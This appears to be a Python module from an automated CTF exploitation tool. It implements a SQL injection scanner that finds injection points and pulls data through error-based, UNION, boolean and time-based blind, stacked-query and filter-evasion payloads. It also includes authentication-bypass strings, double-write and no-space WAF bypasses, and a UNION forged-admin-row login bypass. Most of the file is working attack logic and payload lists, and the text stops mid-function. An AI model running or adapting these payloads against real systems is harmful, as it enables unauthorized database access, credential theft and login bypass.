# -*- coding: utf-8 -*-
"""模块三: SQL 注入 (SqliScanner)。

注入点自动识别(参数/交互表单/登录口) → 报错/联合/布尔/万能密码/时间盲注 → flag。
六条提取通道:
  4a0 堆叠枚举(多语句可用而关键字被拦: show tables/columns + handler 读行)
  4a 报错型(MySQL updatexml/extractvalue, 20 字符分片拼接)
  4b UNION 联合查询(列数边界佐证 + 回显位标记探测)
  4c 布尔盲注(二分, 跨注入点共享缓存)
  4d 排序盲注(符号被过滤时的字符串比较 oracle, \x7f 尾哨兵)
  4e 无空格通道(拦截型 WAF: 括号代空格/xor 连接/strcmp 代比较)
注入成功但未见 flag 时回显可用 payload + sqlmap 命令。
"""

from __future__ import annotations

import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from typing import Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urljoin, urlparse

import requests

from ..ctx import Ctx
from ..events import Verdict, point_match
from ..flags import find_flags
from ..htmlparse import Form, discover_params_all, parse_forms
from ..http import make_query
from ..sourceutils import payload_echoed

DBMS_ERRORS = {
    "MySQL": ["you have an error in your sql syntax", "mysql", "unknown column",
              "mysql_fetch", "mysqli", "sql syntax", "warning: mysql",
              "mysql_num_rows", "sqlstate[42000]",
              "different number of columns", "used select statements"],
    "PostgreSQL": ["pg_query", "pg_exec", "postgresql", "syntax error at or near",
                   "unterminated quoted string", "psql"],
    "MSSQL": ["microsoft sql", "incorrect syntax near", "unclosed quotation mark",
              "sqlserver", "system.data.sqlclient", "mssql"],
    "Oracle": ["ora-", "oracle error", "quoted string not properly terminated",
               "from dual", "oci_execute"],
    "SQLite": ["sqlite", "sqlite3", "near \"", "unrecognized token",
               "sql logic error"],
}

BOOL_TPLS = [
    "' AND {cond}-- ",
    "' AND {cond}#",
    "\" AND {cond}-- ",
    "') AND ({cond})-- ",
    " AND {cond}-- ",
    " AND {cond}#",
    "' OR {cond}-- ",
    "') OR ({cond})-- ",
]
TIME_TPLS = [
    ("' AND SLEEP(3)-- ", "MySQL"),
    ("' AND pg_sleep(3)-- ", "PostgreSQL"),
    ("'; WAITFOR DELAY '0:0:3'-- ", "MSSQL"),
    (" AND SLEEP(3)-- ", "MySQL"),
]
AUTH_PAYLOADS = [
    "admin' -- ", "admin' #", "admin'/*", "' OR 1=1 -- ", "' OR '1'='1",
    "' OR '1'='1' -- ", "' OR '1'='1' #", "') OR ('1'='1", "\" OR \"1\"=\"1",
    "admin' OR '1'='1' -- ", "' or ''='", "admin'--", "1' OR '1'='1",
    "admin') -- ", "' OR 1=1 LIMIT 1 -- ",
]
ERR_EXTRACT_TPLS = [
    "' AND updatexml(1,concat(0x7e,({e}),0x7e),1)-- ",
    "' AND extractvalue(1,concat(0x7e,({e}),0x7e))-- ",
    "' AND updatexml(1,concat(0x7e,({e}),0x7e),1)#",
    " AND updatexml(1,concat(0x7e,({e}),0x7e),1)-- ",
    "') AND updatexml(1,concat(0x7e,({e}),0x7e),1)-- ",
]

# ── 无空格/无比较符通道(拦截型 WAF 常拦: 全部空白字节、=、>、<、*、+、&&、||) ──
# 技法: xor(...)/-(...) 当连接算子; select(x)from(t)where(...) 括号代空格;
# not(strcmp(a,b)) 代 a=b; right(left(s,n),k) 代 substr 分片; count(1) 代 count(*)
NOSPACE_ERR_TPLS = [
    "'xor(updatexml(1,concat(0x7e,({e}),0x7e),1))#",
    "'-(updatexml(1,concat(0x7e,({e}),0x7e),1))#",
    "'xor(extractvalue(1,concat(0x7e,({e}),0x7e)))#",
]

# UNION 构造行登录用的固定密码: 表单密码字段空默认值会被替换成它,
# 构造行的密码列放它的 md5, 与随请求同发的 pw 字段对上(空 pw 会被
# 应用直接判 wrong pass, 必须两侧同为真实值)
LOGIN_PW = "123456"
LOGIN_PW_MD5 = "e10adc3949ba59abbe56e057f20f883e"

# 过滤器拦截响应特征(拦截页本身就是"输入走向 SQL"的信号)
WAF_MARK_RE = re.compile(
    r"sql\s*inject|inject|非法|attack|拦截|blocked|forbidden|hacker|detected", re.I)

# 无空格布尔 oracle: 空格/注释/引号全被滤且无报错回显的数字上下文,
# if() 表达式本身当行选择器(true→id 1 行 / false→id 2 行, 页面内容可判)
NOSPACE_ORACLES = [
    "if({cond},1,2)",
    "0^(if({cond},0,1))",
]

# ── str_replace 关键字过滤的双写绕过 ──
# 靶机常见 str_replace('union','') 之类的一次性删词过滤(子串级、不分大小写、单遍):
# 关键词走私形式 W[:k]+W+W[k:] 删一次 W 后恰好还原成 W。
# 只列"最小删除词": 嵌在长词里的子串(or ⊂ information_schema/password/order/floor、
# and ⊂ rand、substr ⊂ substring)会随子串替换自动走私, 不要单列长词,
# 否则长词里的子串仍会被过滤删掉。
DW_BLACKLIST = [
    "load_file", "outfile", "having", "select", "substr", "union", "where",
    "ascii", "sleep", "char", "into", "like", "from", "hex", "and", "mid",
    "if", "or",
]
_DW_RE = re.compile("|".join(sorted(DW_BLACKLIST, key=len, reverse=True)), re.I)


def double_write(payload: str) -> str:
    """把载荷里的最小删除词换成双写走私形式, 绕过 str_replace 删词过滤。"""
    def rep(m: "re.Match[str]") -> str:
        w = m.group(0)
        k = max(1, len(w) // 2)
        return w[:k] + w + w[k:]
    return _DW_RE.sub(rep, payload)


def is_dw(payload: str) -> bool:
    """判断载荷是否为双写走私形式(内层表达式也要跟着走私)。"""
    low = (payload or "").lower()
    return any(s in low for s in ("ununionion", "selselectect", "seselectlect",
                                  "aandnd", "anandd", "whwhereere", "frfromom"))


UNION_TPLS = [
    "' UNION SELECT {sel}-- ", " UNION SELECT {sel}-- ",
    "' UNION SELECT {sel}#", "') UNION SELECT {sel}-- ",
    # "union select" 整体被关键字过滤时的内联注释变体(排后面:
    # 正常站由前面的模板命中, 被滤站才轮到)
    "' UNION/**/SELECT {sel}-- ", " UNION/**/SELECT {sel}#",
]
ORDER_TPLS = ["' ORDER BY {n}-- ", " ORDER BY {n}-- "]

# ── 堆叠查询枚举通道(4a0) ──
# 多语句(multi_query)可用而 select/update/where 等关键字被整词拦截时,
# 表达式系通道(报错/union/盲注)全灭; show/handler 语句本身不含常见被拦词,
# 是 MySQL/MariaDB 的通用替代读数据通道。{s} 为第二语句占位。
STK_TPLS = [
    "';{s};#",
    "';{s};-- ",
    ";{s};#",
    ";{s};-- ",
    "');{s};#",
]
# show tables 无回显/被拦时的通用表名兜底(常见 CTF 库表)
SQLI_TABLE_GUESSES = [
    "flag", "flags", "flag2", "users", "user", "admin", "words",
    "content", "secret", "data", "message", "info",
]

_IDENT_RX = re.compile(r"[A-Za-z0-9_@$#.\-]{1,64}")
_MINE_PATS = [
    re.compile(r'string\(\d+\)\s*"([^"]{1,64})"'),      # var_dump 字符串
    re.compile(r'"([^"\s]{1,64})"'),                    # 双引号字面量
    re.compile(r"'([^'\s]{1,64})'"),                    # 单引号字面量
    re.compile(r">\s*([A-Za-z0-9_@$#.\-]{1,64})\s*<"),  # HTML 单元格文本
]
# 回显解析噪音: 渲染层/SQL 元数据常用词, 不当标识符进枚举
_IDENT_NOISE = {
    "string", "array", "null", "none", "true", "false", "yes", "no",
    "pri", "mul", "uni", "br", "pre", "div", "span", "td", "tr", "th",
    "html", "body", "head", "type", "key", "default", "extra", "comment",
}


def mine_identifiers(text: str) -> List[str]:
    """从堆叠语句的结果回显里挖标识符(表名/列名)。

    var_dump/引号字面量/HTML 单元格三类渲染都覆盖, 只收标识符形态的词;
    纯数字短串(行 id 之类)不当标识符, 6 位以上的数字串保留(无语义表名是
    CTF 惯用, 如 1919810931114514)。"""
    out: List[str] = []
    for pat in _MINE_PATS:
        for m in pat.finditer(text or ""):
            w = m.group(1).strip()
            if not _IDENT_RX.fullmatch(w) or w.lower() in _IDENT_NOISE:
                continue
            if w.isdigit() and len(w) < 6:
                continue
            if w not in out:
                out.append(w)
    return out[:24]


def quote_ident(name: str) -> str:
    """MySQL 标识符反引号包裹(数字开头的表名必须包裹)。"""
    return "`" + (name or "").replace("`", "``") + "`"
EXPRS = {
    "mysql": [
        "@@version",
        "(SELECT flag FROM flag LIMIT 1)",
        "(SELECT group_concat(flag) FROM flag)",
        "(SELECT flag FROM flags LIMIT 1)",
        "(SELECT group_concat(flag) FROM flags)",
        "(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())",
        "(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema=database())",
        "(SELECT group_concat(username,0x3a,password) FROM users)",
    ],
    "sqlite": [
        "sqlite_version()",
        "(SELECT flag FROM flag LIMIT 1)",
        "(SELECT group_concat(flag) FROM flag)",
        "(SELECT group_concat(sql) FROM sqlite_master WHERE type='table')",
    ],
    "generic": [
        "(SELECT flag FROM flag LIMIT 1)",
        "(SELECT group_concat(flag) FROM flag)",
    ],
}


def detect_dbms(text: str) -> Optional[str]:
    low = (text or "").lower()
    for dbms, sigs in DBMS_ERRORS.items():
        if any(s in low for s in sigs):
            return dbms
    return None


# 错误页判定(收紧版): detect_dbms 的信号含裸 "mysql"/"mssql" 等宽词,
# 页面页脚 "Powered by MySQL" 会恒命中——用来丢弃"报错页回显"的闸口必须
# 用这里的错误特征, 不能用宽指纹, 否则整条 UNION 通道被误杀。
SQL_ERROR_SIGS = [
    "you have an error in your sql syntax", "sql syntax", "sqlstate[",
    "warning: mysql", "mysql_query", "mysqli", "pg_query", "psql",
    "incorrect syntax near", "syntax error at or near",
    "unclosed quotation mark", "quoted string not properly terminated",
    "unterminated quoted string", "unknown column", "xpath syntax error",
    "division by zero", "subquery returns more than", "operand should contain",
    "invalid use of group function", "unrecognized token", "sql logic error",
    "ora-", "microsoft sql", "fatal error", "stack trace:", "uncaught exception",
    "traceback (most recent call last)", "whoops.",
]


def is_error_page(text: str) -> bool:
    """响应是否为错误页(报错回显/异常页)——UNION 回显位等"要干净数据"的闸口用。"""
    low = (text or "").lower()
    return any(s in low for s in SQL_ERROR_SIGS)


# 报错回显里的占位值: 靶机对拿不到数据的表达式回固定占位串(如 ~zz~)时,
# 不能当成提取结果继续拼接/当表名遍历。
# 只收"几乎不可能是真数据"的填充词: 单字符(0/1/x/z)曾在此列, 会把合法的短数据
# 当占位丢掉——分片拼接里末片恰好是 "1" 时连尾字符都被截掉; 页内报错若回显
# 单个数字也会被误判成"无数据"。
ERR_PLACEHOLDERS = {"xx", "zz", "null", "test", "error", ""}


def adapt_quote(tpls: List[str], brk: str) -> List[str]:
    """按已确认的引号突破形态改写载荷模板前缀。

    注入点若是双引号围栏, ' 前缀的报错/UNION 模板突不出去;
    确认突破形态后把模板前缀 ' / ') 换成 " / ")。"""
    if '"' not in (brk or ""):
        return tpls
    out = []
    for t in tpls:
        if t.startswith("')"):
            out.append('")' + t[2:])
        elif t.startswith("'"):
            out.append('"' + t[1:])
        else:
            out.append(t)
    return out


def resp_diff(a: Optional[requests.Response], b: Optional[requests.Response]) -> bool:
    if a is None or b is None:
        return a is not b
    if a.status_code != b.status_code:
        return True
    # 全文比较: 真实靶机常把关键差异渲染在页面深处(如登录结果 div),
    # 只比前几百字符会把"注入成功"误判成无差异
    return (a.text or "") != (b.text or "")


class SqliScanner:
    name = "sqli"
    label = "SQL注入"

    # 盲注提取缓存/锁挂在 Ctx 上(见 Ctx.blind_cache), 不做类属性:
    # 类属性会在交互模式的多目标之间串数据

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self.injected = False        # 是否已确认注入点
        self.worked_payloads: List[Tuple[str, str]] = []   # (位置, payload)

    # ---------- 发现注入点 ----------
    def _discover(self) -> Tuple[List[Tuple[str, str, str]], List[Form]]:
        """返回 (GET 注入点 [(param, sample_url, base_value)], POST 表单)。"""
        home = self.ctx.cached(self.cfg.url)
        html = home.text if home is not None else ""
        gets: List[Tuple[str, str, str]] = []
        seen_points = set()
        for name, sample in discover_params_all(html, self.cfg.url):
            q = urlparse(sample).query
            val = parse_qs(q, keep_blank_values=True).get(name, ["1"])[0]
            key = (name, sample)
            if key in seen_points:
                continue
            seen_points.add(key)
            gets.append((name, sample, val or "1"))
        # 常见参数兜底
        for name in ("id", "name", "user", "username", "page", "cat", "search",
                     "q", "keyword", "file", "sort", "order", "p", "type"):
            if not any(g[0] == name for g in gets):
                gets.append((name, self.cfg.url, "1"))
        forms = parse_forms(html, self.cfg.url) if html else []
        # 同目录下其他页面的表单(限制 3 个)
        for m in re.finditer(r"""href\s*=\s*["']([^"'<>?#]+\.(?:php|asp|aspx|jsp|html?))["']""",
                             html or "", re.I):
            u = urljoin(self.cfg.url, m.group(1))
            r = self.ctx.get(u)
            if r is not None and r.status_code == 200 and r.text:
                for f in parse_forms(r.text, u):
                    if not any(ff.page_url == f.page_url and ff.action == f.action for ff in forms):
                        forms.append(f)
            if len(forms) > 5:
                break
        return gets, forms

    # ---------- 发送封装 ----------
    def _send_get(self, sample: str, param: str, value: str) -> Optional[requests.Response]:
        return self.ctx.get(make_query(sample, param, value))

    def _send_form(self, form: Form, data: Dict[str, str]) -> Optional[requests.Response]:
        """按表单声明的 method 发送(GET 表单必须走 query, 很多后端只读 $_GET)。
        空字段填良性默认值: 很多后端对空参数直接早退(如 "Input your xxx"),
        不填会导致 SQL 根本没被执行、注入静默失败。"""
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        data = {k: (v if v not in (None, "") else "1") for k, v in data.items()}
        try:
            if (form.method or "GET").upper() == "GET":
                return self.ctx.get(action, params=data)
            return self.ctx.post(action, data=data)
        except requests.RequestException:
            return None

    def _send_post(self, form: Form, field: str, value: str) -> Optional[requests.Response]:
        data = dict(form.fields)
        data[field] = value
        return self._send_form(form, data)

    # ---------- 探测 ----------
    def _probe_point(self, send: Callable[[str], Optional[requests.Response]],
                     base_value: str, where: str) -> None:
        """send(value) -> Response; 按 报错/布尔/时间 顺序探测并利用。"""
        if self.ctx.stopped:
            return
        baseline = send(base_value)
        if baseline is None:
            baseline = send(base_value)     # 偶发连接抖动重试一次
        if baseline is None:
            self.log.detail(f"SQLi 跳过 {where}: 基线请求失败")
            return
        self.ctx.feed(baseline.text or "", where)
        base_text = baseline.text or ""

        # 双写形式排在原载荷后: 原载荷全部无效时才触发,
        # 命中即说明存在 str_replace 删词过滤(避免猜测式探测的误报)
        dw_bools = [double_write(t) for t in BOOL_TPLS]
        bool_tpls = BOOL_TPLS + dw_bools

        # 1) 报错型
        dbms = None
        err_tpl = None
        for suf in ("'", "\"", "\\'", "')", "\")"):
            r = send(base_value + suf)
            if r is None:
                continue
            self.ctx.feed(r.text or "", where)
            d = detect_dbms(r.text or "")
            if d and detect_dbms(base_text) != d:
                dbms = d
                err_tpl = suf
                self.injected = True
                self.log.ok(f"SQL 报错注入确认 [{d}]: {where}")
                self.worked_payloads.append((where, base_value + suf))
                self.ctx.add_finding(
                    self.label, "inject",
                    f"报错型注入确认 ({d}): {where}",
                    payload=base_value + suf,
                    evidence=(r.text or "").strip()[:160],
                )
                break

        # 2) 布尔型
        oracle_tpl = None
        if not self.ctx.stopped:
            for tpl in bool_tpls:
                t = send(base_value + tpl.format(cond="1=1"))
                f = send(base_value + tpl.format(cond="1=2"))
                if t is None or f is None:
                    continue
                self.ctx.feed(t.text or "", where)
                # 真/假响应必须不同, 且至少一侧贴近基线(排除随机噪音)
                if resp_diff(t, f) and (not resp_diff(t, baseline) or not resp_diff(f, baseline)):
                    oracle_tpl = tpl
                    self.injected = True
                    self.log.ok(f"布尔盲注确认: {where}  模板: {tpl}")
                    self.worked_payloads.append((where, base_value + tpl.format(cond="1=1")))
                    self.ctx.add_finding(
                        self.label, "inject",
                        f"布尔盲注确认: {where}",
                        payload=base_value + tpl.format(cond="1=1 / 1=2"),
                    )
                    if tpl in dw_bools:
                        self.log.ok(f"双写绕过生效(原载荷全无效) → 疑似 str_replace 关键字过滤: {where}")
                        self.ctx.add_finding(
                            self.label, "filter",
                            f"str_replace 关键字过滤, 双写绕过: {where}",
                            payload=base_value + tpl.format(cond="1=1"))
                    break

        # 3) 时间型(模板按已确认的引号形态适配)
        #    差分计时: sleep 载荷与"同形但函数名破坏"的对照交替发, 只有 sleep
        #    显著慢于对照才确认。纯绝对阈值会被背景延迟骗出误报——全量跑时段
        #    目标可能整体拖到 5s(限速/网络抖动), 此时任何载荷都"延迟 5s"。
        if not oracle_tpl and not dbms and self.cfg.time_based and not self.ctx.stopped:
            brk = err_tpl or "'"
            time_tpls = adapt_quote(TIME_TPLS, brk) + [
                (double_write(t), d) for t, d in adapt_quote(TIME_TPLS, brk)]

            def timed(value: str) -> Tuple[bool, float]:
                t0 = time.time()
                r = send(value)
                return r is not None, time.time() - t0

            ok, ctrl = timed(base_value + "1os")
            if ok:
                for tpl, d in time_tpls:
                    ok_s, dt = timed(base_value + tpl)
                    ok_c, ctrl2 = timed(base_value + "1os")
                    ctrl = ctrl2
                    if not (ok_s and ok_c) or dt < 2.8 or dt - max(ctrl, ctrl2) < 2.0:
                        continue
                    # 复测一轮: 瞬时抖动/限速窗口只造成单侧延迟, 复测不过换模板
                    ok_s2, dt2 = timed(base_value + tpl)
                    ok_c2, ctrl3 = timed(base_value + "1os")
                    ctrl = ctrl3
                    if not (ok_s2 and ok_c2) or dt2 < 2.8 or dt2 - max(ctrl2, ctrl3) < 2.0:
                        continue
                    self.injected = True
                    dbms = d
                    self.log.ok(f"时间盲注确认 [{d}]: {where} 延迟 {dt2:.1f}s "
                                f"(对照 {max(ctrl2, ctrl3):.1f}s)")
                    self.worked_payloads.append((where, base_value + tpl))
                    self.ctx.add_finding(
                        self.label, "inject",
                        f"时间盲注确认 ({d}): {where}", payload=base_value + tpl)
                    break

        # 3.5) 过滤型注入点兜底: 空格/引号/注释全被滤时 1)~3) 全灭, 但拦截
        #      响应本身就是注入点信号 —— if(1=1,1,2) 全括号 oracle 直接探,
        #      响应可判即确认并就地无空格盲注提取
        if not dbms and not oracle_tpl and not self.ctx.stopped:
            for suf in ("'", " 1"):
                r = send(base_value + suf)
                if r is not None and resp_diff(r, baseline) and \
                        WAF_MARK_RE.search(r.text or ""):
                    self.ctx.add_finding(
                        self.label, "filter",
                        f"SQL 注入过滤响应(关键字/空格被拦): {where}",
                        payload=base_value + suf,
                        evidence=(r.text or "").strip()[:120])
                    break
            tpl = self._nospace_oracle(send, base_text)
            if tpl:
                self.injected = True
                self.log.ok(f"无空格布尔盲注确认: {where}  模板: {tpl}")
                self.worked_payloads.append((where, tpl.format(cond="1=1")))
                self.ctx.add_finding(
                    self.label, "inject",
                    f"无空格布尔盲注确认(过滤型): {where}",
                    payload=tpl.format(cond="1=1 / 1=2"))
                if self._nospace_blind(send, where, base_text, tpl=tpl,
                                       announced=True):
                    return

        # 4) 利用提取
        if dbms or oracle_tpl:
            self._extract(send, base_value, where, dbms, oracle_tpl, err_tpl or "'",
                          base_text)

    # ---------- 堆叠枚举 ----------
    def _stacked_extract(self, send: Callable[[str], Optional[requests.Response]],
                         base_value: str, where: str, brk: str,
                         base_text: str = "") -> bool:
        """4a0) 堆叠枚举通道: 多语句可用而关键字被拦时, 用 show/handler 直读库表。

        确认双信号: ① 报错差分——必然报错的坏语句报错而 do 1 不报错,
        说明第二语句真被执行; ② 结果回显——show tables 比基线多出标识符。
        返回 True = 已拿到 flag。"""
        if self.ctx.stopped:
            return False
        tpl = None
        for t in adapt_quote(STK_TPLS, brk):
            st = send(base_value + t.format(s="show tables"))
            bt = send(base_value + t.format(s="oneshot_stmt_x"))
            if st is None or bt is None:
                continue
            stx, btx = st.text or "", bt.text or ""
            self.ctx.feed(stx, where)
            if is_error_page(btx) and not is_error_page(stx):
                tpl = t
                break
            if (not is_error_page(stx)
                    and set(mine_identifiers(stx)) - set(mine_identifiers(base_text))):
                tpl = t
                break
        if tpl is None:
            return False
        self.log.ok(f"堆叠查询可用, 进入 show/handler 枚举: {where}")
        self.worked_payloads.append((where, base_value + tpl.format(s="show tables")))
        self.ctx.add_finding(
            self.label, "stacked",
            f"堆叠查询枚举通道可用: {where}",
            payload=base_value + tpl.format(s="show tables"))
        return self._stacked_enum(send, base_value, where, tpl, base_text)

    def _stacked_enum(self, send: Callable[[str], Optional[requests.Response]],
                      base_value: str, where: str, tpl: str,
                      base_text: str = "") -> bool:
        """show tables 挖表名 → show columns(handler 读行)逐表扫:
        flag 可能在行值、列名(CTF 惯用)或建表语句里, 每条回显都过 find_flags。"""
        got_all: List[str] = []

        def run(s: str) -> str:
            if self.ctx.stopped:
                return ""
            r = send(base_value + tpl.format(s=s))
            text = (r.text if r is not None else "") or ""
            for f in find_flags(text, self.cfg.flag_policy):
                self.ctx.add_flag(f, f"SQLi 堆叠读取 {where}")
                got_all.append(f)
            return text

        # 表名取"语句净输出": 响应标识符 − 基线标识符, 免把原查询行值当表名试
        base_names = set(mine_identifiers(base_text))
        stmt_names = mine_identifiers(run("show tables"))
        tables = [w for w in stmt_names if w not in base_names] or stmt_names
        for g in SQLI_TABLE_GUESSES:
            if g not in tables:
                tables.append(g)
        for t in tables[:8]:
            if self.ctx.stopped:
                break
            qt = quote_ident(t)
            run(f"show columns from {qt}")
            run(f"handler {qt} open;handler {qt} read first;"
                f"handler {qt} read next;handler {qt} close")
            run(f"show create table {qt}")
        if got_all:
            self.ctx.add_finding(
                self.label, "flag",
                f"堆叠枚举提取数据: {where} -> {got_all[0]}",
                payload=base_value + tpl.format(s="show tables"))
            return True
        return False

    # ---------- 提取 ----------
    def _extract(self, send: Callable[[str], Optional[requests.Response]],
                 base_value: str, where: str,
                 dbms: Optional[str], oracle_tpl: Optional[str],
                 brk: str = "'", base_text: str = "") -> None:
        dialect = (dbms or "MySQL").lower()

        # 4a0) 堆叠枚举: 多语句可用而关键字被拦时的直读通道(show/handler 无黑名单词)
        if dbms in (None, "MySQL") and self._stacked_extract(
                send, base_value, where, brk, base_text):
            return
        exprs = EXPRS.get(dialect if dialect in EXPRS else "generic", EXPRS["generic"])

        # 4a) 报错型提取 (MySQL); 双写形式兜底 str_replace 过滤; 模板随引号形态适配
        if dbms == "MySQL":
            err_base = adapt_quote(ERR_EXTRACT_TPLS, brk)
            err_tpls = err_base + [double_write(t) for t in err_base]
            for e in exprs:
                for tpl in err_tpls:
                    if self.ctx.stopped:
                        return
                    e2 = double_write(e) if is_dw(tpl) else e
                    r = send(base_value + tpl.format(e=e2))
                    if r is None:
                        continue
                    text = r.text or ""
                    self.ctx.feed(text, where)
                    m = re.search(r"~([^~]{2,200})~", text)
                    if m and detect_dbms(text) == "MySQL" and is_error_page(text):
                        data = m.group(1)
                        if data.strip().lower() in ERR_PLACEHOLDERS:
                            continue
                        self.log.ok(f"报错提取数据: {data[:120]}")
                        for f in find_flags(data, self.cfg.flag_policy):
                            self.ctx.add_flag(f, f"SQLi 报错提取 {where}")
                        self.worked_payloads.append((where, base_value + tpl.format(e=e2)))
                        if find_flags(data, self.cfg.flag_policy) or "flag" in data.lower():
                            self.ctx.add_finding(
                                self.label, "flag",
                                f"报错注入提取数据: {where}",
                                payload=base_value + tpl.format(e=e2))
                            return

            # 4a2) 报错通道全表遍历: flag 常藏在无语义表名的业务行里(CTF 惯用)
            if not self.ctx.stopped and self._error_enumerate(send, base_value, where, brk):
                return

        # 4b) 联合查询
        union_ok = False
        if not self.ctx.stopped:
            union_ok = self._union_extract(send, base_value, where, exprs, brk)

        # 4c) 布尔盲注提取(UNION 通道可用时不必再盲注兜底, 避免慢速且易出乱码)
        if oracle_tpl and self.cfg.blind and not union_ok and not self.ctx.stopped:
            if self._blind_extract(send, base_value, where, oracle_tpl, exprs):
                return

        # 4d) 排序盲注兜底: 符号被过滤/无回显时, 用 union+order by 的行序
        #     当字符串比较 oracle, 爆破原查询首列(通常是文件路径/关键数据)
        if self.cfg.blind and not union_ok and not self.ctx.stopped:
            self._sort_extract(send, base_value, where)

        # 4e) 无空格通道兜底: 拦截型 WAF(空白字节/=/</>/* 全拦)时的最后手段
        if not self.ctx.stopped:
            if self._nospace_extract(send, base_value, where):
                return

        # 4f) 无空格布尔盲注: 空格/注释/引号全被滤且无报错回显时,
        #     if(cond,1,2) 全括号表达式当行选择器按响应内容二分
        if self.cfg.blind and not self.ctx.stopped:
            if self._nospace_blind(send, where, base_text):
                return

    def _union_extract(self, send: Callable[[str], Optional[requests.Response]],
                       base_value: str, where: str,
                       exprs: List[str], brk: str = "'") -> bool:
        """返回 True 表示 UNION 通道可用(或已提取到 flag), 供上层跳过盲注兜底。"""
        order_base = adapt_quote(ORDER_TPLS, brk)
        union_base = adapt_quote(UNION_TPLS, brk)
        order_tpls = order_base + [double_write(t) for t in order_base]
        union_tpls = union_base + [double_write(t) for t in union_base]
        cols = 0
        baseline = send(base_value)
        base_text = (baseline.text if baseline else "") or ""

        # 页面稳定性预检: 响应带随机 token/时间戳时"与基线不同"恒真, 单靠它会把
        # 列数锁到假值(随后回显位探测全报错, 整条 UNION 通道静默报废)。
        # 不稳定页只认"报错边界"佐证; 稳定页允许无边界宽松采信(有些站根本没有
        # 可识别的报错页——mock 这类"任意列数都不报错"的宽容实现靠它保底)。
        pa = send(base_value + union_tpls[0].format(sel="1"))
        pb = send(base_value + union_tpls[0].format(sel="1"))
        noisy = pa is not None and pb is not None and resp_diff(pa, pb)
        if noisy:
            self.log.detail(f"页面响应不稳定, UNION 列数需报错边界佐证: {where}")

        # 列数: UNION SELECT 递增列优先 —— ORDER BY 的 order/or 常被删词过滤双杀,
        # 走不通时再退 ORDER BY; 只接受"证明已跳出字符串字面量"的模板
        # (出现过报错/差异才算数, 否则载荷一直躺在引号里当普通文本, 会假数到满格)。
        # 判据: 取第一个"不报错且与基线不同"的 n 当候选, 并继续探 n+1 ——
        # 上界又见报错页(报错→成功→又报错)才叫边界坐实, 列数可信度最高。
        for tpl in union_tpls:
            first_ok = 0            # 候选列数
            saw_err_after = False   # 候选值之上是否又见报错页
            for n in range(1, 13):
                sel = ",".join(str(i + 1) for i in range(n))
                r = send(base_value + tpl.format(sel=sel))
                if r is None:
                    break
                text = r.text or ""
                self.ctx.feed(text, where)
                if is_error_page(text):
                    if first_ok:
                        saw_err_after = True
                        break
                    continue            # 列数不匹配的报错页, 试下一 n
                if not first_ok and resp_diff(r, baseline):
                    first_ok = n
                    if n == 12:
                        break
                    continue            # 继续探 n+1 看边界
            if not first_ok:
                continue
            if saw_err_after or not noisy:
                cols = first_ok
                if not saw_err_after:
                    self.log.detail(
                        f"UNION 列数 {cols} 无报错边界佐证(站内报错页不可识别), "
                        f"按行宽差异采信: {where}")
                break
            self.log.detail(f"列数候选 {first_ok} 既无报错边界佐证又遇页面不稳定, "
                            f"弃用该模板: {where}")
        if cols == 0:
            for otpl in order_tpls:
                got = 0
                for n in range(1, 16):
                    r = send(base_value + otpl.format(n=n))
                    if r is None:
                        break
                    body = r.text or ""
                    self.ctx.feed(body, where)
                    if is_error_page(body) or resp_diff(r, baseline):
                        break
                    got = n
                else:
                    continue            # 模板全程无报错无差异 → 没跳出字面量, 弃用
                if got:
                    cols = got
                    break
        if cols:
            self.log.detail(f"UNION 列数: {cols} ({where})")

        # UNION 构造行登录绕过: 登录框点 union 可用时把 admin 行直接构造进
        # 结果集 —— 密码列放 md5(空串), 恰配表单其他字段的空默认值, 服务端
        # md5($pw) 与构造行命中即以 admin 登录, flag 常在登录后页面。
        # 无回显位也能用(不依赖 marker), 有界 36 发。
        if not self.ctx.stopped:
            self.log.detail(f"UNION 构造行登录绕过探测(列数候选 {cols}): {where}")
            md5_empty = "d41d8cd98f00b204e9800998ecf8427e"  # 空pw形态, 二选
            # 列数探测在"报错页不可识别"的站上会被骗成假值(如 1),
            # 这里自带猜测序列: 探测值优先, 常见列数 3/2/4/5 兜底
            guesses = [g for g in dict.fromkeys([cols, 3, 2, 4, 5, 6])
                       if 2 <= g <= 6]
            budget = 40
            done = False
            for pass_val in ("'%s'" % LOGIN_PW_MD5, "'%s'" % md5_empty):
                for n in guesses:
                    for tpl in union_tpls[:2]:
                        for uc in range(1, n + 1):
                            for pc in range(1, n + 1):
                                if done or self.ctx.stopped or budget <= 0:
                                    break
                                if uc == pc:
                                    continue
                                budget -= 1
                                # 剥离会话 cookie 再发: 探测流量留下的会话状态
                                # 会污染登录判定(同载荷带旧 cookie 直接 wrong pass)
                                self.ctx.http.clear_cookies()
                                parts = [str(i + 1) for i in range(n)]
                                parts[uc - 1] = "'admin'"
                                parts[pc - 1] = pass_val
                                sel = ",".join(parts)
                                r = send(base_value + tpl.format(sel=sel))
                                if r is None:
                                    continue
                                text = r.text or ""
                                self.ctx.feed(text, where)
                                found = find_flags(text, self.cfg.flag_policy)
                                if found:
                                    pay = base_value + tpl.format(sel=sel)
                                    for f in found:
                                        self.ctx.add_flag(
                                            f, f"UNION 构造行登录 {where}")
                                    self.ctx.add_finding(
                                        self.label, "flag",
                                        f"UNION 构造行登录绕过出 flag: {where}",
                                        payload=pay)
                                    self.worked_payloads.append((where, pay))
                                    done = True
                                    break
                            if done:
                                break
                        if done:
                            break
                    if done:
                        break
                if done:
                    break
            if done:
                return True

        # 找回显位: 每列用独立标记值(31337 起), 页面普通数字(页码/日期)不误命中
        marker_col = 0
        mark_base = 31337
        union_tpl = ""

        def confirm(tpl: str, n: int, col: int, sel: str) -> None:
            """回显位标记真渲染 = UNION 通道坐实(正证据), 记 findings/payload。"""
            self.injected = True
            self.worked_payloads.append((where, base_value + tpl.format(sel=sel)))
            self.ctx.add_finding(
                self.label, "inject",
                f"UNION 注入确认 列数={n} 回显位={col}: {where}",
                payload=base_value + tpl.format(sel=sel))
            if is_dw(tpl):
                self.ctx.add_finding(
                    self.label, "filter",
                    f"str_replace 关键字过滤, 双写绕过(UNION): {where}",
                    payload=base_value + tpl.format(sel=sel))

        def marker_probe(tpl: str, n: int) -> int:
